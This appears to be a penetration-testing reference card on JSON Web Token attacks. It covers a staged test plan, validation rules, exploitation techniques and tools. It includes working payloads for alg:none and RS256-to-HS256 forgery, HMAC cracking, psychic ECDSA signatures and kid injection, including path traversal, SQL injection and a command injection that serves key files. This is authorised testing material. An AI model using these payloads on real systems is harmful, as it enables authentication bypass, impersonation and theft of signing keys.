# JWT Vulnerabilities (JSON Web Tokens)

`pentesting-web/hacking-jwt-json-web-tokens.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/hacking-jwt-json-web-tokens.md)

> Attacks against JSON Web Tokens - forging/tampering claims by abusing weak or skipped signature verification, weak secrets, unsafe key selection (alg confusion, kid/jku/x5u/x5c), and lifecycle flaws - to escalate privileges or impersonate users.

## Fire when you see (fingerprints)
- Three base64url segments separated by dots starting with eyJ (Authorization: Bearer, custom headers, or cookies like n8n-auth / session)
- Burp regex: [= ]eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9._-]* or eyJ...\.eyJ...\....
- Header alg values: HS256/RS256/ES256/none; header params jku, x5u, x5c, jwk, kid
- Exposed JWKS endpoints: /.well-known/jwks.json, /api/auth/jwks; OIDC /.well-known/openid-configuration
- Stacks: n8n, pac4j-jwt (JWE-wrapped inner JWT), PAN-OS/GlobalProtect CAS, Entra/Microsoft APIs, Java (ES256 psychic-sig), Metabase/Keycloak/Auth0
- Token stored in sessionStorage/localStorage/JS-accessible cookie in SPAs
- exp claim long-lived or absent; claims like role, id, username, email, sub, groups, scope, upn, tid, aud, appid


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* Burp regex `[= ]eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9._-]*` across `Authorization: Bearer`, custom headers, cookies (`n8n-auth`/`session`); decode header+payload in JWT Editor · *expect:* a 3-segment `eyJ` token with a readable `alg` + authz claims (`role`/`id`/`sub`/`groups`/`exp`) · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] two controlled accounts (low-priv attacker + victim/admin-ish); proxy on; capture a clean baseline authed request carrying the token; note where the token was first seen (client-side = signing key may be exposed).

**P1 · Surface mapping**
- [P1.1] catalog the token: `alg` (HS*/RS*/ES*/none), header params present (`kid`/`jku`/`x5u`/`x5c`/`jwk`), authz-gating claims (`role`/`id`/`sub`/`groups`/`scope`/`upn`/`tid`/`aud`/`appid`), `exp` (long-lived/absent?), stack (n8n / pac4j-jwt / PAN-OS CAS / Entra / Metabase-Keycloak-Auth0).
- [P1.2] locate key material: JWKS at `/.well-known/jwks.json`, `/api/auth/jwks`, OIDC `/.well-known/openid-configuration`; and any source repo with a committed example HMAC/JWK secret (completeness-review primitive) to test against the live verifier.

**P2 · Detection probes**
- [P2.1] *do:* signature-skip probes — (a) flip/delete signature bytes and replay; (b) set `alg` to `none`/`None`/`NONE` casing variants and strip the signature (JWT Editor) · *expect:* either still accepted = no / skipped verification · *→* pass: P4 (forge freely) · fail: P2.2.
- [P2.2] *do:* tamper-data oracle — change `username`/`role` to admin WITHOUT touching the signature, replay · *expect:* error-vs-page-change-vs-no-change tells whether the signature is checked and whether the claim is authz-relevant · *→* pass: P3/P4 per signal.
- [P2.3] *do:* jku/x5u SSRF probe — point the header URL at Collaborator (JWT Editor Embed Collaborator / `jwt_tool -X s`) · *expect:* key-fetch callback to Collaborator · *→* pass: P4 (JWKS spoof) + P5 (SSRF). floor: benign OOB callback only — prove reach, no internal exfil.
- [P2.4] *do:* duration/lifecycle check — replay after `exp` passes (`jwt_tool -R`), and after logout/password-reset · *expect:* still accepted = lifecycle flaw · *→* pass: P5 (persistence).

**P3 · Confirmation**
- [P3.1] *do:* deterministic forge-and-accept — via the channel P2 flagged, produce ONE minimally-tampered token changing a single authz claim, replay vs baseline · *expect:* server grants the tampered identity/role where baseline did not — unambiguous single-variable proof · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* HMAC-forge paths — (a) HS256 weak-secret crack `jwt_tool -C -d wordlist` / `hashcat -m 16500` (see Payloads); (b) RS256→HS256 confusion using the server RSA public key as the HMAC secret (openssl extraction in Payloads); re-sign in JWT Editor · *expect:* a validly-signed forged token accepted · floor: offline, controlled token.
- [P4.2] *do:* key-selection forge — embedded `jwk` (CVE-2018-0114) / `jku` repoint to attacker JWKS / `x5u`-`x5c` attacker cert (also fix `n`/`e`/`x5t`), re-sign with attacker private key · *expect:* server verifies with the attacker key · floor: prove acceptance on your own session, no destructive action.
- [P4.3] *do:* ES256/384/512 psychic signature (CVE-2022-21449) — all-zero `r=s` signature (base64url `A`×86/128/176, see Payloads) · *expect:* a verifier skipping the range-check accepts the forgery with no key · *→* full forgery.
- [P4.4] *do:* privilege rung — with any working forge, set `role`/`id`/`sub`/`groups` to admin on YOUR controlled token · *expect:* admin-gated response granted · floor: your own escalated account; if the admin view exposes third-party PII, redact one record and stop.

**P5 · Escalation & chaining**
- [P5.1] lifecycle persistence: token accepted after logout/password-reset/email-change/role-downgrade = persistent impersonation — demonstrate on the controlled victim account.
- [P5.2] `kid` abuse → path traversal (`/dev/null` empty-secret, see Payloads) / SQLi (`UNION SELECT 'ATTACKER'`) / OS-command injection → RCE + private-key exfil. Chain → SQLi, command injection. floor: `kid` OS-injection RCE only on a controlled target, a single benign-command proof; never on shared infra.
- [P5.3] jku/x5u SSRF → internal reachability (chain → SSRF); cross-service relay of a shared-issuer token → account spoofing. floor: cross-service relay on a third-party JWT provider may need explicit permission (legal grey — Notes); do not fire without it.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture per finding: original token (decoded header+payload) + forged token + the single changed claim/alg/key + baseline-denied vs forged-granted raw req/resp + HAR/screenshot. Even an accepted forgery — separately verify `exp`/`aud`/`iss`/token-type actually gate access before claiming impact (Notes). A recovered-from-memory partial token is token recovery, not a key attack. Severity = demonstrated ceiling (role reached / data read). Run the 8-gate.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control to this card's `## Live results` and engagement memory — note which alg/key-selection worked, which JWKS endpoint, which secret source; a verified-signature wall is a first-class refutation.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** via the verification weakness P2 flagged, ONE token with a SINGLE changed variable (one authz claim, or `alg`, or the signing key / key-selection header) is accepted and returns the elevated identity/role on YOUR OWN session where the untampered baseline token is denied — AND a logged-out / broken-signature negative control for the same request MUST stay denied (proves the signature is load-bearing, not universal-accept). Even on acceptance, separately confirm `exp`/`aud`/`iss`/token-type actually gate access before claiming impact.
- **Success shapes:** the full forge-channel set — signature not verified (flipped/deleted sig bytes or tamper-without-resign accepted); `alg:none`/`None`/`NONE` casing; HS256 weak-secret crack + re-sign; RS256→HS256 confusion (server RSA public key as HMAC secret); embedded `jwk` (CVE-2018-0114) / `jku`·`x5u`·`x5c` attacker key (also fix `n`/`e`/`x5t`); ES256/384/512 all-zero `r=s` psychic sig (base64url `A`×86/128/176 per alg); pac4j JWE-wrapped PlainJWT (`toSignedJWT()`→null skips verification); `kid` traversal to an empty/predictable file (`/dev/null`, `k=AA==`) used as HMAC secret. jku/x5u key-fetch confirms via an SSRF OOB callback; `kid` SQLi/OS-injection via that class's oracle (per-OS RCE marker/OOB). A tamper rejected on EVERY channel (verified-signature wall) is a first-class refutation; a partial token recovered from memory is token recovery, not a key attack.
- **Benign proof (floor):** forge only YOUR OWN controlled token, one variable changed; set `role`/`id`/`sub`/`groups` to admin on your own account and observe one admin-gated response; jku/x5u → one benign unique-token OOB callback (no internal exfil); `kid` OS-injection → a single read-only benign command / OOB on a controlled target; if an admin view exposes third-party PII, redact one record and stop.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — full auth bypass / pre-auth forgery impersonating another principal (none·RS→HS·psychic-sig·pac4j on an unauthenticated verifier) or `kid`→RCE; High — forgery yielding cross-account/privileged access behind an authenticated precondition (recorded separately, never silently discounted). Band from the role/data the forged token actually reached.
- **Fallback:** clean deterministic oracle (forged accepted + baseline denied + logged-out/broken-sig control denied); if impact is judged, the access-control judge is grounded in the per-role access map (`COVERAGE-MODEL.md`).

**Dedup:** collapse-by-root-cause · key = the verifier component + the mishandled trust channel (unverified-signature / `alg`-confusion / `none` / key-selection) — one verifier fix regardless of how many claims are forged; count the identities/roles reachable (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Run jwt_tool -M at against a user-specific endpoint and watch for green lines; dump token with -Q
- Signature-enforcement sanity: flip/delete bytes in signature and replay - acceptance = no verification
- Tamper-data test: change username to admin without touching signature; error message vs page change vs no-change tells if signature is checked
- Origin check: was token first seen client-side (key maybe exposed) or server-side; decode header/payload in Burp JWT Editor
- Duration check: token >24h or never expires; store and replay after exp passes (jwt_tool -R)
- jku/x5u SSRF probe: point header URL at Collaborator (JWT Editor Embed Collaborator payload / jwt_tool -X s) and watch for callback
- PAN-OS CAS passive triage: GET /global-protect/prelogin.esp, parse <cas-auth>yes</cas-auth> and PanOSversion from the embedded <saml-request> JWT


## Exploitation
- alg:none - set header alg to None and strip signature (JSON Web Token / JWT Editor extension)
- HMAC secret brute force for HS256: jwt_tool -C -d wordlist.txt or hashcat -m 16500 with rules, then re-sign in JWT Editor
- RS256->HS256 key confusion (CVE-2016-5431/10555): use the server RSA public key as the HMAC secret to forge a valid signature (JWT Editor HMAC Key Confusion / JOSEPH)
- New/embedded public key in header (CVE-2018-0114): embed attacker jwk/n/e so server verifies with attacker key
- JWKS spoofing via jku: repoint jku to attacker-hosted JWKS and re-sign with attacker private key
- x5u: repoint to attacker-hosted PEM cert chain; x5c: embed attacker self-signed cert (also update n/e/x5t)
- kid abuse: directory disclosure (/key/12345(.pem)), path traversal to predictable-content file (/dev/null with k=AA==, /proc/sys/kernel/randomize_va_space=2), SQLi in kid lookup (UNION SELECT 'ATTACKER'), OS command injection -> RCE/SSRF
- ES256/384/512 psychic signature (CVE-2022-21449): all-zero r=s=0 signature (base64url 'A' repeated 86/128/176) accepted by verifiers skipping the range check - full forgery with no key
- JWE-wrapped PlainJWT bypass (pac4j-jwt CVE-2026-29000): wrap an alg=none inner JWT in a JWE encrypted with the exposed RSA public key; toSignedJWT() returns null so signature check is skipped
- ES256 same-nonce reuse -> recover private key
- Derive signing secret from leaked config+DB: jwt_secret=sha256(encryption_key[::2]); forge per-user hash and drop token into session cookie


## Escalation
- Tampered role/id/sub/groups claims -> privilege escalation to admin
- Cross-service relay: token issued by a shared JWT service for one client replayed to another -> account spoofing
- Forged external identity (upn=admin) mapped to a local app account -> bounded query / admin lookup
- jku/x5u SSRF -> internal reachability
- kid OS injection -> RCE and private-key exfiltration
- Lifecycle: token still accepted after logout/password-reset/email-change/role-downgrade = persistent impersonation
- PAN-OS CAS: full auth bypass; same SSO path /SAML20/SP/ACS can reach different privileged backends (VPN login vs admin auth)


## Bypasses
- alg=none / casing variants to skip signature
- RS256->HS256 using public key as symmetric secret
- PlainJWT inside JWE to skip inner signature verification (pac4j)
- All-zero ECDSA signature range-check bypass (psychic signatures)
- kid path traversal to empty/predictable file used as HMAC secret
- JTI replay: 4-digit ID space (0001-9999) collides with 10001 after forcing 10,000 intervening requests


## Payloads
```
python3 jwt_tool.py -M at -t "https://api.example.com/..." -rh "Authorization: Bearer eyJ..."
hashcat -a 0 -m 16500 jwt.txt wordlist.txt -r best64.rule
RS256->HS256: openssl s_client -connect host:443 </dev/null | sed -n '/BEGIN/,/END/p' > chain.pem; openssl x509 -pubkey -in chain.pem -noout > pubkey.pem (use as HMAC key)
kid traversal: python3 jwt_tool.py <JWT> -I -hc kid -hv "../../dev/null" -S hs256 -p ""
kid SQLi: non-existent-index' UNION SELECT 'ATTACKER';-- -
kid OS inject: /root/res/keys/secret7.key; cd /root/res/keys/ && python -m SimpleHTTPServer 1337&
ES256 psychic sig: H=header, P=payload, S=$(printf 'A%.0s' $(seq 1 86)); Authorization: Bearer $H.$P.$S
jku/x5u SSRF: set header jku/x5u to Collaborator URL, watch for key-fetch callback
n8n derive: jwt_secret=sha256(encryption_key[::2]).hexdigest(); jwt_hash=b64(sha256(f'{email}:{password_hash}'))[:10]; jwt.encode({'id':user_id,'hash':jwt_hash}, jwt_secret,'HS256')
PlainJWT for JWE: base64url(header{alg:none}) + '.' + base64url(claims) + '.' then jwe.JWE encrypt with RSA-OAEP-256/A256GCM public key
```


## Tools
- jwt_tool (decode, tamper -T/-I, crack -C, modes -M at, jku -X s, expiry -R)
- Burp JWT Editor (decode/re-sign, HMAC Key Confusion, none, embedded JWK, jku/x5u Collaborator, CVE-2018-0114)
- Burp 'JSON Web Token' / JOSEPH extensions
- Burp SignSaboteur (sign-saboteur) - launch JWT attacks from Burp
- hashcat -m 16500 (GPU HS256 cracking)
- jwtlint - offline static triage (alg:none, RS->HS --expect-alg, jku/x5u/jwk/x5c, kid injection, missing exp, secrets in claims, --crack)
- openssl (extract pubkey / generate attacker cert+key)
- NodeRSA script (build/extract n,e for embedded key forgery)


## Notes
- Goal of every attack: get the server to accept a tampered payload via weak verification, weak secret, or unsafe key selection
- Public key can verify but not sign; recovering a partial JWT from process memory is token recovery, not a key attack - still must check exp/aud/token-type
- Even a verified token needs separate exp, aud, iss, and token-type checks before claiming access
- PAN-OS CAS: HS256/384/512 dispatches HMAC with the certificate PEM bytes as secret; needs device mTLS credential + aud (CSP account id via SN->license API or TID claim) to actually forge - passive version triage is safe
- Cross-service relay testing on a third-party JWT provider may require explicit permission (legal grey area)


## Related
- generic-hacking/brute-force.md#jwt
- saml-attacks/ (same ECDSA zero-sig check applies to SAML/WebAuthn)
- OAuth / OIDC / SSO flows
- SSRF (jku/x5u key retrieval)
- SQLi / command injection (kid)
- IANA JWT registered claims



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Published example signing keys left in deployment: raw describes comparing a source-repo's example signing secret (e.g. Jwt.Key / appsettings.json like HardHatC2) against the live config and forging tokens if the server still validates with the published key. This is a distinct lead from the leaked-config+DB derivation the card keeps; the card has no 'known/published example secret' primitive. Card should add it to Exploitation/Detection (check source repos for committed example HMAC/JWK secrets and test them against the deployed verifier).
